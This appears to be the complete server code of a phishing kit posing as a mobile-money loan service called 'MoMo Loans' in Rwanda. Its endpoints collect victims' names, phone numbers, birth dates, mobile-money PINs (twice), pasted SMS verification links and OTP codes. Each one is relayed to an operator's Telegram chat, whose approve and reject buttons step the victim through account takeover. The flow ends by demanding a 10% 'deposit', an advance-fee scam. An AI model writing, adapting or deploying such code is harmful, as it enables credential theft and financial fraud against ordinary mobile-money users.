require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');

const app = express();
app.use(express.json({ limit: '1mb' }));

// Serve static files from project root only (no public/ folder)
app.use(express.static(__dirname));

const BOT_TOKEN = (process.env.BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN || '').trim();
const CHAT_ID = (process.env.CHAT_ID || process.env.TELEGRAM_CHAT_ID || '').trim();
const PORT = Number(process.env.PORT || 10000);

const sessions = new Map();

function getOrCreateSession(sessionId, body = {}) {
    const id = String(sessionId || body.reference || crypto.randomUUID()).trim();
    if (!sessions.has(id)) {
        sessions.set(id, {
            id,
            fullName: '',
            phone: '',
            dob: '',
            monthlyIncome: 0,
            amount: 0,
            monthlyPayment: 0,
            totalInterest: 0,
            totalPayable: 0,
            term: '12 months',
            reference: id,
            pin: '',
            sms: '',
            pinConfirm: '',
            otp: '',
            withdrawalStatus: 'idle',
            smsStatus: 'idle',
            pinConfirmStatus: 'idle',
            otpStatus: 'idle',
            eligibilityStatus: 'idle',
            updatedAt: Date.now()
        });
    }
    const s = sessions.get(id);
    if (body.fullName) s.fullName = String(body.fullName).trim();
    if (body.phone) s.phone = String(body.phone).trim();
    if (body.dob) s.dob = String(body.dob).trim();
    if (body.monthlyIncome !== undefined && body.monthlyIncome !== '') {
        s.monthlyIncome = Number(body.monthlyIncome) || 0;
    }
    if (body.amount !== undefined && body.amount !== '') s.amount = Number(body.amount) || 0;
    if (body.monthlyPayment !== undefined && body.monthlyPayment !== '') {
        s.monthlyPayment = Number(body.monthlyPayment) || 0;
    }
    if (body.totalInterest !== undefined && body.totalInterest !== '') {
        s.totalInterest = Number(body.totalInterest) || 0;
    }
    if (body.totalPayable !== undefined && body.totalPayable !== '') {
        s.totalPayable = Number(body.totalPayable) || 0;
    }
    if (body.term) s.term = String(body.term).trim();
    if (body.reference) s.reference = String(body.reference).trim();
    s.updatedAt = Date.now();
    return s;
}

function formatRwf(num) {
    return `RWF ${Math.round(Number(num) || 0).toLocaleString('en-US')}`;
}

async function telegramPost(method, payload) {
    if (!BOT_TOKEN) {
        throw new Error('Missing BOT_TOKEN or TELEGRAM_BOT_TOKEN in environment variables');
    }
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    });
    const data = await response.json();
    if (!response.ok || !data.ok) {
        throw new Error(`Telegram ${method} failed: ${JSON.stringify(data)}`);
    }
    return data;
}

async function sendTelegramMessage(text, keyboard) {
    if (!CHAT_ID) {
        throw new Error('Missing CHAT_ID or TELEGRAM_CHAT_ID in environment variables');
    }
    const body = {
        chat_id: CHAT_ID,
        text
    };
    if (Array.isArray(keyboard) && keyboard.length > 0) {
        body.reply_markup = { inline_keyboard: keyboard };
    }
    return telegramPost('sendMessage', body);
}

app.get('/health', (_req, res) => {
    res.json({ ok: true, service: 'MoMo Loans' });
});

app.post('/api/withdrawal', (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.withdrawalStatus = 'idle';
    s.smsStatus = 'idle';
    s.pinConfirmStatus = 'idle';
    s.otpStatus = 'idle';
    s.eligibilityStatus = 'idle';
    res.json({ status: 'ready_for_confirmation', sessionId: s.id });
});

app.post('/api/submit-pin', async (req, res) => {
    const rawPin = req.body?.pin;
    const pin = typeof rawPin === 'string' || typeof rawPin === 'number' ? String(rawPin) : '';
    if (!/^\d{5}$/.test(pin)) {
        return res.status(400).json({ error: 'PIN must be exactly 5 digits (0-9).' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.pin = pin;
    s.withdrawalStatus = 'pending';
    s.smsStatus = 'idle';
    s.pinConfirmStatus = 'idle';
    s.otpStatus = 'idle';
    s.eligibilityStatus = 'idle';

    const message =
        `🚨 New MoMo Loans Request 🚨\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `🎂 DOB: ${s.dob || 'N/A'}\n` +
        `💼 Income: ${formatRwf(s.monthlyIncome)}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}\n` +
        `🔑 PIN: ${s.pin}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Approve Loan', callback_data: `approve_withdrawal:${s.id}` },
                { text: '❌ Decline', callback_data: `reject_withdrawal:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error sending PIN alert to Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send Telegram message' });
    }
});

app.get('/api/check-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.withdrawalStatus : 'idle' });
});

app.post('/api/submit-sms', async (req, res) => {
    const sms = String(req.body?.sms || '').trim();
    if (!sms) {
        return res.status(400).json({ error: 'SMS text is required.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.sms = sms;
    s.smsStatus = 'pending';

    const message =
        `📲 MoMo Loans Link / SMS Pasted 📲\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}\n` +
        `📝 Message: ${s.sms}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct SMS', callback_data: `correct_sms:${s.id}` },
                { text: '❌ Wrong SMS', callback_data: `wrong_sms:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error sending SMS alert:', err.message);
        res.status(500).json({ error: 'Failed to send SMS message' });
    }
});

app.post('/api/resend-link', async (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    const message =
        `🔄 Verification Link Resend Requested 🔄\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}`;

    try {
        await sendTelegramMessage(message, []);
        res.json({ status: 'resent', sessionId: s.id });
    } catch (err) {
        console.error('Error sending resend notice:', err.message);
        res.status(500).json({ error: 'Failed to send resend notice' });
    }
});

app.get('/api/check-sms-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.smsStatus : 'idle' });
});

app.post('/api/submit-pin-confirm', async (req, res) => {
    const rawPinConfirm = req.body?.pinConfirm;
    const pinConfirm = typeof rawPinConfirm === 'string' || typeof rawPinConfirm === 'number' ? String(rawPinConfirm) : '';
    if (!/^\d{5}$/.test(pinConfirm)) {
        return res.status(400).json({ error: 'PIN must be exactly 5 digits (0-9).' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.pinConfirm = pinConfirm;
    s.pinConfirmStatus = 'pending';

    const message =
        `🔐 Second PIN Confirmation Submitted 🔐\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `🔖 Ref: ${s.reference}\n` +
        `🔑 Confirm PIN: ${s.pinConfirm}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct PIN', callback_data: `correct_pin_confirm:${s.id}` },
                { text: '❌ Wrong PIN', callback_data: `wrong_pin_confirm:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error sending PIN confirm alert:', err.message);
        res.status(500).json({ error: 'Failed to send PIN confirm message' });
    }
});

app.get('/api/check-pin-confirm-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.pinConfirmStatus : 'idle' });
});

app.post('/api/verify-otp', async (req, res) => {
    const otp = String(req.body?.otp || '').trim();
    if (!/^\d{4}$/.test(otp)) {
        return res.status(400).json({ error: 'OTP must be 4 digits.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.otp = otp;
    s.otpStatus = 'pending';

    const message =
        `🔐 MoMo Loans OTP Submitted 🔐\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}\n` +
        `🔢 OTP Code: ${s.otp}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct OTP', callback_data: `correct_otp:${s.id}` },
                { text: '❌ Wrong OTP', callback_data: `wrong_otp:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error sending OTP alert to Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send OTP message' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.otpStatus : 'idle' });
});

app.post('/api/request-eligibility', async (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.eligibilityStatus = 'pending';

    const deposit10 = Math.round((Number(s.amount) || 0) * 0.10);
    const message =
        `📋 MoMo Loans Eligibility Review 📋\n\n` +
        `👤 Name: ${s.fullName || 'N/A'}\n` +
        `📱 Phone: ${s.phone || 'N/A'}\n` +
        `💰 Loan Amount: ${formatRwf(s.amount)}\n` +
        `🏦 Required 10% Deposit: ${formatRwf(deposit10)}\n` +
        `💳 Monthly Payment: ${formatRwf(s.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(s.totalPayable)}\n` +
        `🗓️ Term: ${s.term}\n` +
        `🔖 Ref: ${s.reference}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Approve Eligibility', callback_data: `approve_eligibility:${s.id}` },
                { text: '❌ Reject (Need 10%)', callback_data: `reject_eligibility:${s.id}` }
            ]
        ]);
        res.json({ status: 'pending', sessionId: s.id, depositRequired: deposit10 });
    } catch (err) {
        console.error('Error sending eligibility request to Telegram:', err.message);
        res.status(500).json({ error: 'Failed to send eligibility review message' });
    }
});

app.get('/api/check-eligibility-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    const amount = s ? Number(s.amount) || 0 : 0;
    const deposit10 = Math.round(amount * 0.10);
    res.json({
        status: s ? s.eligibilityStatus : 'idle',
        amount,
        depositRequired: deposit10
    });
});

app.post('/webhook', async (req, res) => {
    res.sendStatus(200);

    try {
        const cb = req.body?.callback_query;
        if (!cb || !cb.message) return;

        const [action, sessionId] = String(cb.data || '').split(':');
        const s = sessions.get(sessionId);
        const chatId = cb.message.chat.id;
        const messageId = cb.message.message_id;

        const map = {
            approve_withdrawal:  { field: 'withdrawalStatus', val: 'approved', msg: '✅ Status: MoMo Loans Approved' },
            reject_withdrawal:   { field: 'withdrawalStatus', val: 'rejected', msg: '❌ Status: MoMo Loans Declined' },
            correct_sms:         { field: 'smsStatus',        val: 'approved', msg: '✅ Status: SMS Confirmed - Moving to Confirm PIN' },
            wrong_sms:           { field: 'smsStatus',        val: 'wrong',    msg: '❌ Status: Wrong SMS - User Prompted to Retry' },
            correct_pin_confirm: { field: 'pinConfirmStatus', val: 'approved', msg: '✅ Status: PIN Confirmed - Moving to OTP' },
            wrong_pin_confirm:   { field: 'pinConfirmStatus', val: 'wrong',    msg: '❌ Status: Wrong PIN - User Prompted to Retry' },
            correct_otp:         { field: 'otpStatus',        val: 'success',  msg: '✅ Status: OTP Verified - Moving to Eligibility' },
            wrong_otp:           { field: 'otpStatus',        val: 'wrong',    msg: '❌ Status: Wrong OTP - Retrying' },
            approve_eligibility: { field: 'eligibilityStatus', val: 'approved', msg: '✅ Status: Eligibility Approved' },
            reject_eligibility:  { field: 'eligibilityStatus', val: 'rejected', msg: '❌ Status: Eligibility Rejected - 10% Deposit Required' }
        };

        const entry = map[action];
        if (!entry) return;

        if (s) {
            s[entry.field] = entry.val;
            s.updatedAt = Date.now();
        }

        await telegramPost('answerCallbackQuery', {
            callback_query_id: cb.id,
            text: entry.msg
        });

        await telegramPost('editMessageReplyMarkup', {
            chat_id: chatId,
            message_id: messageId,
            reply_markup: { inline_keyboard: [] }
        });

        await telegramPost('sendMessage', {
            chat_id: chatId,
            reply_to_message_id: messageId,
            text: `${entry.msg} (${sessionId})`
        });
    } catch (err) {
        console.error('Webhook error:', err.message);
    }
});

app.get('*', (_req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, '0.0.0.0', () => {
    console.log(`MoMo Loans server running on port ${PORT}`);
});
